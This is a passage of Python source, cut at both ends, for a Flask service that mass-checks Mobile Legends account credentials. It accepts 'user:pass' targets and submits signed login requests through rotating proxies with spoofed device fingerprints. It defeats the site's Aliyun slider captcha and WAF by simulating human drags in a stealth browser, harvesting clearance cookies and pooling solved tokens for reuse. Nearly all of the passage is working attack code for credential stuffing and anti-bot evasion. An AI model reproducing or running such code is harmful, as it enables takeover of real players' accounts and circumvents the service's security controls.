            await _dispatch(cdp, "touchMove", sx + p["x"], sy + dy + R(-0.4, 0.4))
            await asyncio.sleep(p["d"] / 1000)
        await _dispatch(cdp, "touchEnd", sx + dist, sy, keep=True)
        return True
    except Exception as e:
        print(f"  \033[91m* drag err: {e}\033[0m", flush=True)
        return False

async def _solve_waf_in_page(page, ctx, wid=0):
    try:
        present = await page.evaluate(
            "()=>!!document.getElementById('aliyunCaptcha-sliding-slider')")
    except Exception:
        present = False
    if not present:
        return True, "no_slider"

    try:
        await page.wait_for_function(
            "()=>{const s=document.getElementById('aliyunCaptcha-sliding-slider');"
            "if(!s) return false;"
            "const r=s.getBoundingClientRect();"
            "return r.width>10 && r.height>10;}",
            timeout=5000)
    except Exception:
        return False, "slider_not_ready"

    box = await page.evaluate(r"""()=>{
        const s=document.getElementById('aliyunCaptcha-sliding-slider');
        if(!s) return null;
        const r=s.getBoundingClientRect();
        const w=s.closest('#aliyunCaptcha-sliding-wrapper')||s.parentElement;
        const pr=w?w.getBoundingClientRect():r;
        return {x:r.x,y:r.y,w:r.width,h:r.height,mt:pr.width-r.width};
    }""")
    if not box:
        return False, "no_box"

    try:
        pre_acw = {c["name"] for c in await ctx.cookies() if c["name"].startswith("acw")}
    except Exception:
        pre_acw = set()

    _slider_fallback = float(STAGING_SLIDER_DIST) if STAGING_SLIDER_DIST > 0 else 280.0
    dist = min(290.0, max(40.0, box.get("mt", _slider_fallback)))
    verify_ok = {"value": False}

    async def on_response(response):
        url = response.url or ""
        if not any(k in url for k in ("verify","slideVerify","captcha","_____tmd_____")):
            return
        try:
            text = await response.text()
            dbg(f"verify resp: {response.status} {url[-70:]} body={text[:100]}")
            if ('"VerifyResult":true' in text
                or '"success":true' in text
                or '"Success":true' in text):
                verify_ok["value"] = True
        except Exception:
            pass
    page.on("response", on_response)

    sx = box["x"] + box["w"] / 2
    sy = box["y"] + box["h"] / 2
    dbg(f"w{wid} sliding {int(dist)}px")
    dragged = await _human_drag(ctx, page, sx, sy, dist)

    solved, reason = False, ("drag_failed" if not dragged else "slider_still_visible")
    if dragged:
        for _ in range(60):
            if verify_ok["value"]:
                solved, reason = True, "verify_confirmed"; break
            try:
                names = {c["name"] for c in await ctx.cookies()}
            except Exception:
                names = set()
            if {n for n in names if n.startswith("acw")} - pre_acw:
                solved, reason = True, "acw_cookie"; break
            try:
                still = await page.evaluate(
                    "()=>!!document.getElementById('aliyunCaptcha-sliding-slider')")
            except Exception:
                still = True
            if not still:
                await asyncio.sleep(0.25)
                try:
                    names = {c["name"] for c in await ctx.cookies()}
                except Exception:
                    names = set()
                if {n for n in names if n.startswith("acw")} - pre_acw:
                    solved, reason = True, "acw_cookie_after_hide"
                else:
                    reason = "hidden_no_cookie"
                break
            await asyncio.sleep(0.08)

    try: page.remove_listener("response", on_response)
    except Exception: pass
    return solved, reason

async def _poll_login_attempt(page, ctx, wid, promise_var, abort_var,
                              attempt_idx, max_wait_s):
    started = time.time()
    solved = False
    while time.time() - started < max_wait_s:
        try:
            combined = await page.evaluate("""async(pvar)=>{
                const slider = !!document.getElementById('aliyunCaptcha-sliding-slider');
                if (slider) return {slider:true, res:'__PENDING__'};
                if (!window[pvar]) return {slider:false, res:'__PENDING__'};
                const t = new Promise(r=>setTimeout(()=>r('__PENDING__'), 50));
                const res = await Promise.race([window[pvar], t]);
                return {slider:false, res};
            }""", promise_var)
        except Exception:
            combined = {"slider": False, "res": "__PENDING__"}

        if combined.get("res") and combined["res"] != "__PENDING__":
            return combined["res"], solved, "fetch_done"

        if combined.get("slider"):
            dbg(f"w{wid} attempt{attempt_idx} solving slider...")
            ok, _r = await _solve_waf_in_page(page, ctx, wid)
            if ok:
                dbg(f"w{wid} attempt{attempt_idx} verify confirmed")
                solved = True
                re_submit_deadline = time.time() + 12
                while time.time() < re_submit_deadline:
                    try:
                        combined2 = await page.evaluate("""async(pvar)=>{
                            if (!window[pvar]) return {slider:false, res:'__PENDING__'};
                            const t = new Promise(r=>setTimeout(()=>r('__PENDING__'), 100));
                            const res = await Promise.race([window[pvar], t]);
                            return {slider:!!document.getElementById('aliyunCaptcha-sliding-slider'), res};
                        }""", promise_var)
                    except Exception:
                        combined2 = {"slider": False, "res": "__PENDING__"}
                    if combined2.get("res") and combined2["res"] != "__PENDING__":
                        return combined2["res"], solved, "post_solve"
                    if combined2.get("slider"):
                        dbg(f"w{wid} attempt{attempt_idx} new slider post-solve")
                        break
                    await asyncio.sleep(0.1)
                if time.time() >= re_submit_deadline:
                    return None, solved, "post_solve_no_resubmit"
            else:
                dbg(f"w{wid} attempt{attempt_idx} slider solve failed")
                await asyncio.sleep(0.3)

        await asyncio.sleep(POLL_INTERVAL_S)

    return None, solved, "poll_timeout"

async def _async_fetch_waf_browser():
    if not _HAS_BROWSER:
        return None, {}, "browser_not_available", None
    sid = uuid.uuid4().hex[:16]
    dev = random.choice(DEVICES)
    email = 'p_' + ''.join(random.choices(string.ascii_lowercase + string.digits, k=10)) + '@sv.dev'
    pwd   = 'x' + str(random.randint(100, 9999))
    body  = _body3(email, pwd)
    try:
        await _init_warm_pool()
        ctx, page, wid, uses = await _acquire_warm()
    except Exception as e:
        return None, {}, f"pool_acquire:{type(e).__name__}:{str(e)[:120]}", sid
    txt = ""
    try:
        for attempt in range(1, 4):
            for _gi in range(15):
                try:
                    has_waf = await page.evaluate(
                        "()=>!!document.getElementById('aliyunCaptcha-sliding-slider')")
                except Exception:
                    has_waf = False
                if not has_waf:
                    break
                ok_clr, _clr_r = await _solve_waf_in_page(page, ctx, wid)
                if ok_clr:
                    await asyncio.sleep(0.4)
                else:
                    await asyncio.sleep(0.5)
            promise_var = f"__wafPromise{attempt}"
            abort_var   = f"__wafAbort{attempt}"
            fetch_js = _abortable_fetch_js(
                body, var_name=promise_var, abort_var=abort_var,
                timeout_ms=FETCH_TIMEOUT_MS)
            try:
                await page.evaluate(fetch_js)
            except Exception as e:
                dbg(f"w{wid} waf attempt{attempt} eval err: {str(e)[:80]}")
                await asyncio.sleep(0.3)
                continue
            per_attempt_budget = max(20, WAF_FETCH_TIMEOUT_S - 5)
            res, _did_solve, reason = await _poll_login_attempt(
                page, ctx, wid, promise_var, abort_var,
                attempt_idx=attempt, max_wait_s=per_attempt_budget)
            if res:
                txt = res
                break
            try:
                await page.evaluate(_abort_js(promise_var, abort_var))
            except Exception:
                pass
            dbg(f"w{wid} waf attempt{attempt} → {reason}, re-firing")
            await asyncio.sleep(0.2)
        for attempt in range(1, 4):
            try:
                await page.evaluate(_abort_js(f"__wafPromise{attempt}",
                                              f"__wafAbort{attempt}"))
            except Exception:
                pass
        cookies = await _collect_cookies(ctx)
        acw = sorted(n for n in cookies if n.startswith("acw"))
        dbg(f"w{wid} waf cookies after solve: {acw} (total {len(cookies)})")
        try:
            sess = Session(impersonate=dev['imp'], verify=False, proxies=_get_proxy())
            for k, v in cookies.items():
                sess.cookies.set(k, v)
            _store_session(sid, dev, _get_proxy(), _make_ua(dev), sess)
        except Exception:
            pass
        _spawn_rearm(ctx, page, wid, uses)
        if txt and txt.strip().startswith("{"):
            try:
                html = await page.content()
            except Exception:
                html = "<html><body>waf_clear</body></html>"
            return _inject_base(html), cookies, None, sid
        if not txt:
            return None, cookies, "timeout_poll", sid
        if txt.startswith("FETCH_ERR"):
            return None, cookies, txt, sid
        try:
            html = await page.content()
        except Exception:
            html = "<html><body>waf_clear</body></html>"
        return _inject_base(html), cookies, None, sid
    except Exception as e:
        try: _spawn_rearm(ctx, page, wid, uses)
        except Exception: pass
        return None, {}, f"browser_error:{type(e).__name__}:{str(e)[:120]}", sid

def _fetch_waf():
    if not _HAS_BROWSER:
        err = "browser_not_available — install cloakbrowser"
        _log(err, False)
        return None, {}, err, None
    loop = _ensure_waf_loop()
    fut  = asyncio.run_coroutine_threadsafe(_async_fetch_waf_browser(), loop)
    try:
        return fut.result(timeout=WAF_FETCH_TIMEOUT_S + 60)
    except Exception as e:
        return None, {}, f"timeout_or_error:{e}", None

# ══════════════════════════════════════════════════════════════════════════
#  BROWSER-BACKED LOGIN — proxy-aware with isolated browser
# ══════════════════════════════════════════════════════════════════════════
async def _async_browser_login(account, password, user_proxy=None):
    if not _HAS_BROWSER:
        return None, {}, "browser_not_available", None

    sid = uuid.uuid4().hex[:16]
    dev = random.choice(DEVICES)
    body = _body3(account, password)

    browser = None
    ctx = None
    page = None
    wid = -1
    uses = 0
    fresh_ctx = False
    is_broken = False

    if user_proxy:
        proxy_cfg = _parse_proxy_for_browser(user_proxy)
        if not proxy_cfg:
            return None, {}, f"bad_proxy:{str(user_proxy)[:80]}", sid
        try:
            # Dedicated browser for proxied login (pool browsers are direct / no-proxy)
            try:
                browser = await launch_async(headless=False, humanize=True, proxy=proxy_cfg)
            except TypeError:
                browser = await launch_async(headless=False, humanize=True)
            try:
                ctx = await browser.new_context(has_touch=True, proxy=proxy_cfg)
            except TypeError:
                ctx = await browser.new_context(has_touch=True)
            page = await ctx.new_page()
            page.set_default_timeout(120000)
            try:
                await page.goto(LOGIN_PAGE, wait_until="domcontentloaded", timeout=120000)
            except Exception as e:
                dbg(f"proxy ctx goto failed: {str(e)[:120]}")
                try:
                    await ctx.close()
                except Exception:
                    pass
                try:
                    await browser.close()
                except Exception:
                    pass
                is_broken = True
                return None, {}, f"proxy_dead_or_timeout:{type(e).__name__}", sid
            fresh_ctx = True
            print(
                f"  \033[95m* LOGIN proxy ctx ready ({proxy_cfg.get('server')} user={proxy_cfg.get('username','')[:24]})\033[0m",
                flush=True,
            )
        except TypeError as e:
            is_broken = True
            return None, {}, f"proxy_ctx_unsupported:{str(e)[:120]}", sid
        except Exception as e:
            is_broken = True
            return None, {}, f"proxy_ctx:{type(e).__name__}:{str(e)[:120]}", sid
    else:
        print(f"  \033[93m* [login] No proxy, using direct\033[0m", flush=True)
        try:
            await _init_warm_pool()
            ctx, page, wid, uses = await _acquire_warm()
        except Exception as e:
            return None, {}, f"pool_acquire:{type(e).__name__}:{str(e)[:120]}", sid

    txt = ""
    try:
        for attempt in range(1, 5):
            for _gi in range(15):
                try:
                    has_waf = await page.evaluate(
                        "()=>!!document.getElementById('aliyunCaptcha-sliding-slider')")
                except Exception:
                    has_waf = False
                if not has_waf:
                    break
                ok_clr, _clr_r = await _solve_waf_in_page(page, ctx, wid)
                if ok_clr:
                    await asyncio.sleep(0.4)
                else:
                    await asyncio.sleep(0.5)

            promise_var = f"__loginPromise{attempt}"
            abort_var   = f"__loginAbort{attempt}"
            fetch_js = _abortable_fetch_js(
                body, var_name=promise_var, abort_var=abort_var,
                timeout_ms=FETCH_TIMEOUT_MS)
            try:
                await page.evaluate(fetch_js)
            except Exception as e:
                dbg(f"w{wid} attempt{attempt} fetch eval err: {str(e)[:80]}")
                if "Target crashed" in str(e) or "Target closed" in str(e):
                    is_broken = True
                    break
                await asyncio.sleep(0.3)
                continue

            per_attempt_budget = max(20, WAF_FETCH_TIMEOUT_S - 5)
            res, _did_solve, reason = await _poll_login_attempt(
                page, ctx, wid, promise_var, abort_var,
                attempt_idx=attempt, max_wait_s=per_attempt_budget)
            if res:
                txt = res
                break
            try:
                await page.evaluate(_abort_js(promise_var, abort_var))
            except Exception:
                pass
            if reason in ("post_solve_no_resubmit", "poll_timeout"):
                dbg(f"w{wid} attempt{attempt} → {reason}, re-firing")
                await asyncio.sleep(0.2)
                continue
            else:
                dbg(f"w{wid} attempt{attempt} → {reason}")
                break

        for attempt in range(1, 5):
            try:
                await page.evaluate(_abort_js(f"__loginPromise{attempt}",
                                              f"__loginAbort{attempt}"))
            except Exception:
                pass

        cookies = await _collect_cookies(ctx)
        acw = sorted(n for n in cookies if n.startswith("acw"))
        dbg(f"w{wid} login cookies after solve: {acw} (total {len(cookies)})")

        sess_proxy = _make_proxy_dict(user_proxy) if user_proxy else _get_proxy()
        try:
            sess = Session(impersonate=dev['imp'], verify=False, proxies=sess_proxy)
            for k, v in cookies.items():
                sess.cookies.set(k, v)
            _store_session(sid, dev, sess_proxy, _make_ua(dev), sess)
        except Exception:
            pass

        if fresh_ctx:
            try: await ctx.close()
            except Exception: pass
        else:
            _spawn_rearm(ctx, page, wid, uses)

        if not txt:
            return None, cookies, "timeout_poll", sid
        if txt.startswith("FETCH_ERR"):
            return None, cookies, txt, sid
        return txt, cookies, None, sid

    except Exception as e:
        is_broken = True
        if fresh_ctx:
            try: await ctx.close()
            except Exception: pass
        else:
            try: _spawn_rearm(ctx, page, wid, uses)
            except Exception: pass
        return None, {}, f"browser_error:{type(e).__name__}:{str(e)[:120]}", sid
    finally:
        if browser:
            _return_pool_browser(browser, is_broken, reason='')

def _browser_login(account, password, user_proxy=None):
    if not _HAS_BROWSER:
        return None, {}, "browser_not_available", None
    loop = _ensure_waf_loop()
    fut  = asyncio.run_coroutine_threadsafe(
        _async_browser_login(account, password, user_proxy), loop)
    try:
        return fut.result(timeout=WAF_FETCH_TIMEOUT_S + 120)
    except Exception as e:
        return None, {}, f"timeout_or_error:{e}", None

def _waf_sign(op, p):
    p = dict(p)
    p["country"] = ""
    l = "".join(
        f"{k}={p[k]}&"
        for k in sorted(p)
        if p[k] is not None and k not in ("only_check", "sms_type")
    )
    return hashlib.md5((l + f"op={op}").encode()).hexdigest()

def _body3(account, pwd):
    p = {"account": account, "md5pwd": hashlib.md5(pwd.encode()).hexdigest()}
    return json.dumps(
        {"op": "new_login_pwd", "sign": _waf_sign("new_login_pwd", p),
         "params": dict(p, country=""), "lang": "en"},
        separators=(",", ":"),
    )

def _classify(t):
    t = str(t).lstrip()
    if t.startswith("{"):
        return "JSON"
    if "potential threats to the server" in t or "<title>405</title>" in t:
        return "BLOCKED"
    if "AliyunCaptcha" in t or "sceneId" in t:
        return "SLIDER"
    if "renderData" in t:
        return "COMPUTE"
    low = t.lower()
    if "<title>403" in low or "access denied" in low:
        return "BLOCKED403"
    if "too many" in low or "rate limit" in low or "\u9891\u7e41" in t:
        return "RATELIMIT"
    if "<html" in low or "<!doctype" in low:
        return "HTML"
    return "LAIN"

_LAYER_HINT = {
    "LAIN":        "empty/plain-text body (device-token drop or proxy interstitial)",
    "HTML":        "unrecognised HTML (WAF/anti-bot interstitial or CDN error page)",
    "BLOCKED403":  "403 access denied",
    "RATELIMIT":   "rate-limited by WAF",
    "COMPUTE":     "JS anti-bot compute page (needs VM harness)",
    "SLIDER":      "captcha challenge re-issued on login POST",
    "BLOCKED":     "405 request-blocked page",
}

def _describe(text, limit=200):
    t = str(text or "")
    snip = t[:limit].replace("\n", " ").replace("\r", " ")
    body = ""
    try:
        j = json.loads(t) if t.lstrip().startswith("{") else None
        if isinstance(j, dict):
            keys = [k for k in ("code", "message", "msg", "error", "Error") if k in j]
            body = " ".join(f"{k}={j[k]}" for k in keys)[:120]
    except Exception:
        pass
    return f"len={len(t)} head={snip!r}" + (f" json<{body}>" if body else "")

def _inject_base(html):
    if "<base" not in html.lower():
        base = '<base href="%s">' % (LOGIN_URL + '/')
        mh = re.search(r"<head[^>]*>", html, re.I)
        if mh:
            html = html[:mh.end()] + base + html[mh.end():]
        else:
            html = base + html
    return html

_PREFETCH_QUEUE = queue.Queue(maxsize=int(os.getenv("WAF_PREFETCH_QUEUE", "48")))
_PREFETCH_TARGET = int(os.getenv("WAF_PREFETCH_TARGET", "24"))
_PREFETCH_MAX_AGE = 50.0
_fetch_throttle_lock = threading.Lock()
_last_fetch_time = 0.0

def _throttled_fetch_waf():
    global _last_fetch_time
    with _fetch_throttle_lock:
        now = time.time()
        elapsed = now - _last_fetch_time
        if elapsed < 0.15:
            time.sleep(0.15 - elapsed)
        _last_fetch_time = time.time()
        return _fetch_waf()

def _prefetch_worker(delay_startup=0.0):
    if delay_startup > 0:
        time.sleep(delay_startup)
    while True:
        try:
            with pending_logins_lock:
                has_pending = any(e['status'] == 'pending' for e in pending_logins.values())
            if has_pending and _PREFETCH_QUEUE.qsize() < _PREFETCH_TARGET:
                res = _throttled_fetch_waf()
                if res and res[0]:
                    _PREFETCH_QUEUE.put((res, time.time()))
                    print(f"  \033[96m[PREFETCH POOL] +1 Slider (siap={_PREFETCH_QUEUE.qsize()}/{_PREFETCH_TARGET})\033[0m", flush=True)
                else:
                    time.sleep(0.2)
            else:
                time.sleep(0.1)
        except Exception:
            time.sleep(0.5)

_prefetch_started = False
_prefetch_lock = threading.Lock()

def _ensure_prefetch_pool():
    global _prefetch_started
    with _prefetch_lock:
        if not _prefetch_started:
            _prefetch_started = True
            for i in range(4):
                t = threading.Thread(target=_prefetch_worker, args=(i * 0.15,), daemon=True)
                t.start()

@app.route('/api/waf')
def api_waf():
    cnt, need_reset = _bump_cycle()
    if need_reset:
        drained = 0
        while not _PREFETCH_QUEUE.empty():
            try:
                _PREFETCH_QUEUE.get_nowait()
                drained += 1
            except Exception:
                break
        with pending_logins_lock:
            n_pending = len(pending_logins)
        print(f"  \033[93m* CYCLE BOUNDARY #{cnt} * drained={drained} pending_kept={n_pending}\033[0m", flush=True)
        return jsonify({
            'ok': False, 'error': 'cycle_reset',
            'detail': f'cycle #{cnt} boundary - reload page',
            'cycle_count': cnt, 'cycle_every': CYCLE_EVERY,
        }), 200

    with pending_logins_lock:
        for entry in pending_logins.values():
            if entry['status'] == 'pending':
                entry['status'] = 'solving'
                pid = entry['id']
                html = entry['waf_html']
                cookies = entry['cookies']
                sid = pid
                with waf_sessions_lock:
                    waf_sessions[sid] = {
                        'sess': entry['sess'],
                        'dev': entry['dev'],
                        'proxy': entry['proxy'],
                        'ua': entry['ua'],
                        'ts': time.time(),
                    }
                print(f"  \033[96m[API /api/waf] SERVING PENDING [{pid}] {entry['account'][:20]} (cycle={cnt})\033[0m", flush=True)
                return jsonify({'ok': True, 'html': html, 'cookies': cookies, 'sid': sid,
                                'pending_id': pid, 'login_body': entry['body'], 'cycle_count': cnt})

    html, cookies, err, sid = _fetch_waf()
    if not html:
        return jsonify({
            'ok': False, 'error': 'fetch_failed',
            'detail': err or 'unknown',
            'cycle_count': cnt,
        }), 502
    with waf_sessions_lock:
        if sid and sid not in waf_sessions:
            try:
                dev = random.choice(DEVICES)
                sess = Session(impersonate=dev['imp'], verify=False, proxies=_get_proxy())
                for k, v in (cookies or {}).items():
                    sess.cookies.set(k, v)
                waf_sessions[sid] = {
                    'sess': sess, 'dev': dev, 'proxy': _get_proxy(),
                    'ua': _make_ua(dev), 'ts': time.time(),
                }
            except Exception:
                pass
    return jsonify({'ok': True, 'html': html, 'cookies': cookies, 'sid': sid,
                    'cycle_count': cnt})

@app.route('/api/token', methods=['POST'])
def api_recv_token():
    global total_ok
    d = request.get_json(force=True)
    if not d or not d.get('u_asig'):
        return jsonify({'ok': True})

    sig = d['u_asig']
    sid = d.get('sid')
    pending_id = d.get('pending_id')

    if pending_id:
        target = None
        with pending_logins_lock:
            _e = pending_logins.get(pending_id)
            if _e and _e['status'] == 'solving':
                target = _e
        if not target:
            print(f"  \033[93m* TOKEN pending_id={pending_id} not in 'solving' state * ignoring (stale solve)\033[0m", flush=True)
            return jsonify({'ok': False, 'error': 'pending_mismatch'})

        age = time.time() - target.get('ts', time.time())
        if age > TOKEN_EXPIRY:
            print(f"  \033[93m* POST-SOLVE SKIPPED [{pending_id}] {target['account'][:20]} * solve is {age:.0f}s old (limit {TOKEN_EXPIRY}s)\033[0m", flush=True)
            with pending_logins_lock:
                target['status'] = 'done'
                target['result'] = {'ok': False, 'error': 'stale_token', 'retryable': True,
                                    'detail': f'token age {age:.0f}s > {TOKEN_EXPIRY}s'}
            return jsonify({'ok': True, 'pending_login': True})

        full_url = d.get('full_url', '')
        if full_url:
            login_url = re.sub(r'^https?://localhost(?::\d+)?', LOGIN_URL.rstrip('/'), full_url)
        else:
            u_atoken = d.get('u_atoken', '')
            u_asig = d.get('u_asig', '')
            login_url = LOGIN_URL + '/?u_atoken=' + _url_quote(u_atoken, safe='') + '&u_asig=' + _url_quote(u_asig, safe='')

        sess = target['sess']
        headers = target['headers']
        body = target['body']
        proxy_short = target['proxy']['https'].split('@')[-1] if target['proxy'] else 'direct'

        pin = target.get('mint_cookies') or {}
        try:
            sess.cookies.clear()
        except Exception:
            pass
        for k, v in pin.items():
            sess.cookies.set(k, v)
        for k, v in (d.get('cookies') or {}).items():
            if k not in pin:
                sess.cookies.set(k, v)

        print(f"  \033[94m-> POST-SOLVE LOGIN [{pending_id}] {target['account'][:20]} proxy={proxy_short} cookies={sorted(pin)}\033[0m", flush=True)

        try:
            r = sess.post(login_url, headers=headers, data=body, timeout=25)
            login_response = r.text
            layer = _classify(login_response)
            print(f"  \033[94m* POST-SOLVE RESULT [{pending_id}] status={r.status_code} {layer} {_describe(login_response)}\033[0m", flush=True)
            with pending_logins_lock:
                target['status'] = 'done'
                if layer == 'JSON':
                    target['result'] = {'ok': True, 'status_code': r.status_code, 'body': login_response}
                else:
                    target['result'] = {
                        'ok': False,
                        'error': f'post_solve_{layer}',
                        'detail': _LAYER_HINT.get(layer, '') + ' | ' + _describe(login_response),
                        'status_code': r.status_code,
                        'body': login_response[:4000],
                        'retryable': True,
                    }
        except Exception as e:
            err = f"post_solve_request_failed: {type(e).__name__}: {e}"
            print(f"  \033[91m* {err}\033[0m", flush=True)
            with pending_logins_lock:
                target['status'] = 'done'
                target['result'] = {'ok': False, 'error': err, 'retryable': True}

        return jsonify({'ok': True, 'pending_login': True})

    dev_info = None
    if sid:
        with waf_sessions_lock:
            if sid in waf_sessions:
                dev_info = waf_sessions[sid].get('dev')
    if dev_info:
        d['device'] = dev_info['model']
        d['impersonate'] = dev_info['imp']
        d['cv'] = dev_info['cv']
        d['brand'] = dev_info['brand']
        d['ver'] = dev_info['ver']
    with lock:
        if sig in known_sigs:
            _log(f"* Duplicate token skipped: {sig[:20]}...", False)
            return jsonify({'ok': True, 'duplicate': True})
        known_sigs.add(sig)
        d['_added'] = time.time()
        token_pool.append(d)
        total_ok += 1
    _log(f"* #{total_ok} asig={sig[:24]}...")
    print(f"  \033[92m* Token #{total_ok}\033[0m * {sig[:30]}...", flush=True)
    _save_token_url(d)
    return jsonify({'ok': True})

@app.route('/api/fail', methods=['POST'])
def api_recv_fail():
    global total_fail
    total_fail += 1
    _log("* Failed", False)
    return jsonify({'ok': True})

@app.route('/api/verdict', methods=['POST'])
def api_recv_verdict():
    global total_valid, total_invalid
    d = request.get_json(force=True, silent=True) or {}
    kind = (d.get('kind') or '').lower()
    if kind not in ('valid', 'invalid', 'error'):
        return jsonify({'ok': False, 'error': 'bad_kind'}), 400
    with lock:
        if kind == 'valid':
            total_valid += 1
        elif kind == 'invalid':
            total_invalid += 1
    fired = record_login_verdict(kind)
    return jsonify({'ok': True, 'reset': fired})

@app.route('/api/tokens')
def api_consume():
    _track_consumer(request.remote_addr)
    now = time.time()
    with lock:
        while token_pool and (now - token_pool[0].get('_added', now)) > TOKEN_EXPIRY:
            expired = token_pool.popleft()
            _log(f"* Token expired: {expired.get('u_asig','?')[:20]}...", False)
        if not token_pool:
            return jsonify({'error': 'empty'}), 503
        t = token_pool.popleft()
        used_sigs.add(t.get('u_asig', ''))
    return jsonify({
        'u_atoken': t.get('u_atoken', ''),
        'u_asig':   t.get('u_asig', ''),
        'cookies':  t.get('cookies', {}),
        'ts':       t.get('ts', 0),
        'device':   t.get('device', ''),
        'impersonate': t.get('impersonate', 'chrome'),
        'cv':       t.get('cv', ''),
        'brand':    t.get('brand', ''),
        'ver':      t.get('ver', ''),
    })

@app.route('/api/token-url')
def api_consume_url():
    _track_consumer(request.remote_addr)
    now = time.time()
    with lock:
        while token_pool and (now - token_pool[0].get('_added', now)) > TOKEN_EXPIRY:
            expired = token_pool.popleft()
            _log(f"* Token expired: {expired.get('u_asig','?')[:20]}...", False)
        if not token_pool:
            return jsonify({'error': 'empty'}), 503
        t = token_pool.popleft()
        used_sigs.add(t.get('u_asig', ''))
    atoken = t.get('u_atoken', '')
    asig = t.get('u_asig', '')
    url = f"{LOGIN_URL}/?u_atoken={atoken}&u_asig={asig}"
    return jsonify({
        'ok': True,
        'url': url,
        'cookies': t.get('cookies', {}),
        'ts': t.get('ts', 0),
        'expires_in': max(0, int(TOKEN_EXPIRY - (now - t.get('_added', now)))),
    })

def _try_login_once(account, password, kill_gen_snapshot, user_proxy=None):
    pid = uuid.uuid4().hex[:12]

    txt, cookies, err, sid = _browser_login(account, password, user_proxy)
    if err:
        print(f"  \033[93m* LOGIN [{pid}] {account[:20]} browser err: {err}\033[0m", flush=True)
        return ('retry', f'browser_{err}', None)

    layer = _classify(txt or "")

    if layer == 'JSON':
        acw = sorted(n for n in cookies if n.startswith("acw"))
        print(f"  \033[92m* LOGIN [{pid}] {account[:20]} JSON via browser (cookies: {acw})\033[0m", flush=True)
        return ('json', txt, 200)

    if layer == 'SLIDER' or 'AliyunCaptcha' in (txt or "") or 'sceneId' in (txt or ""):
        waf_html = _inject_base(txt)
    else:
        print(f"  \033[93m* LOGIN [{pid}] {account[:20]} browser R1_{layer} — retrying\033[0m", flush=True)
        return ('retry', f'browser_R1_{layer}', None)

    dev = random.choice(DEVICES)
    ua = _make_ua(dev)
    lang_hdr = random.choice(['en-US,en;q=0.9', 'id-ID,id;q=0.9,en-US;q=0.8,en;q=0.7'])
    if user_proxy:
        proxy_dict = _make_proxy_dict(user_proxy)
    else:
        proxy_dict = _get_proxy()
        print(f"  \033[93m* [login-fallback] No proxy, using direct\033[0m", flush=True)

    try:
        sess = Session(impersonate=dev['imp'], verify=False, proxies=proxy_dict)
    except Exception as e:
        return ('retry', f'session_init:{e}', None)

    for k, v in (cookies or {}).items():
        try:
            sess.cookies.set(k, v)
        except Exception:
            pass

    sec = _make_sec_headers(dev)
    headers = {
        'Content-Type':      'application/json',
        'Accept':            'application/json, text/plain, */*',
        'Accept-Language':   lang_hdr,
        'Origin':            'https://mtacc.mobilelegends.com',
        'Referer':           'https://mtacc.mobilelegends.com/',
        'User-Agent':        ua,
        'X-Requested-With':  'com.mobile.legends',
        'Sec-Fetch-Dest':    'empty',
        'Sec-Fetch-Mode':    'cors',
        'Sec-Fetch-Site':    'same-site',
    }
    headers.update(sec)

    md5pwd = hashlib.md5(password.encode()).hexdigest().lower()
    p = {"account": account, "md5pwd": md5pwd}
    payload = {
        "op": "new_login_pwd",
        "sign": _waf_sign("new_login_pwd", p),
        "params": dict(p, country=""),
        "lang": "en",
    }
    body = json.dumps(payload, separators=(',', ':'))

    entry = {
        'id': pid, 'account': account, 'password': password, 'body': body,
        'sess': sess, 'dev': dev, 'proxy': proxy_dict, 'ua': ua, 'headers': headers,
        'waf_html': waf_html, 'cookies': dict(cookies or {}),
        'mint_cookies': dict(cookies or {}),
        'status': 'pending', 'result': None, 'ts': time.time(),
    }
    with pending_logins_lock:
        pending_logins[pid] = entry
    print(f"  \033[96m* LOGIN QUEUED [{pid}] {account[:20]} * waiting for SOLVER_JS drag...\033[0m", flush=True)

    t0 = time.time()
    while time.time() - t0 < 120:
        if _current_kill_gen() != kill_gen_snapshot:
            with pending_logins_lock:
                pending_logins.pop(pid, None)
            print(f"  \033[93m* LOGIN [{pid}] aborted by kill_gen bump\033[0m", flush=True)
            return ('retry', 'killed_by_user', None)
        with pending_logins_lock:
            _pe = pending_logins.get(pid)
            if _pe and _pe['status'] == 'done':
                result = _pe['result']
                pending_logins.pop(pid, None)
                return ('done', result, None)
        time.sleep(0.3)

    with pending_logins_lock:
        pending_logins.pop(pid, None)
    print(f"  \033[91m* LOGIN TIMEOUT [{pid}] {account[:20]} * slider not solved in 120s\033[0m", flush=True)
    _record_timeout()
    return ('retry', 'captcha_timeout', None)

def _run_login(account, password, user_proxy):
    MAX_ATTEMPTS = 3
    last_reason = 'unknown'
    last_attempt = 0
    for attempt in range(1, MAX_ATTEMPTS + 1):
        last_attempt = attempt
        tag = f" (proxy: {str(user_proxy)[:40]})" if user_proxy else " (direct)"
        print(f"  \033[96m* LOGIN ATTEMPT {attempt}/{MAX_ATTEMPTS} [{account[:20]}]{tag}\033[0m", flush=True)
        kill_snap = _current_kill_gen()
        kind, payload, status_code = _try_login_once(account, password, kill_snap, user_proxy)
        if kind == 'json':
            _record_alive()
            return jsonify({'ok': True, 'status_code': status_code, 'body': payload,
                            'attempts_used': attempt})
        if kind == 'done':
            _record_alive()
            if isinstance(payload, dict):
                payload['attempts_used'] = attempt
            return jsonify(payload)
        last_reason = payload
        print(f"  \033[93m* attempt {attempt} failed: {payload}\033[0m", flush=True)
        if payload == 'killed_by_user':
            return jsonify({
                'ok': False, 'error': 'killed_by_user',
                'detail': 'user pressed kill/reset',
                'retryable': True,
            }), 503
        if attempt < MAX_ATTEMPTS:
            _wait = 2.0 * attempt
            _t0 = time.time()
            while time.time() - _t0 < _wait:
                if _current_kill_gen() != kill_snap:
                    break
                time.sleep(0.1)

    return jsonify({
        'ok': False, 'error': 'all_attempts_failed',
        'detail': last_reason, 'attempts_used': last_attempt,
    }), 502

@app.route('/api/login', methods=['POST'])
@app.route('/check', methods=['POST'])
@app.route('/api/check', methods=['POST'])
def api_login():
    d = request.get_json(force=True, silent=True) or {}
    if 'target' in d and isinstance(d['target'], str) and ':' in d['target']:
        acc, pwd = d['target'].split(':', 1)
        d.setdefault('account', acc)
        d.setdefault('password', pwd)
    if not d.get('account') or not d.get('password'):
        return jsonify({'ok': False, 'error': 'missing_params',
                        'detail': 'send account+password, or target:"user:pass"'}), 400
    user_proxy = (d.get('proxy') or '').strip() or None
    if not user_proxy:
        print(f"  \033[93m* [login] No proxy, using direct\033[0m", flush=True)
    return _run_login(d['account'], d['password'], user_proxy)

@app.route('/api/kill', methods=['POST'])
def api_kill():
    global _prefetch_started, total_fail
    new_gen = _bump_kill_gen()
    old_cycle = _reset_cycle()
    with pending_logins_lock:
        killed_pending = len(pending_logins)
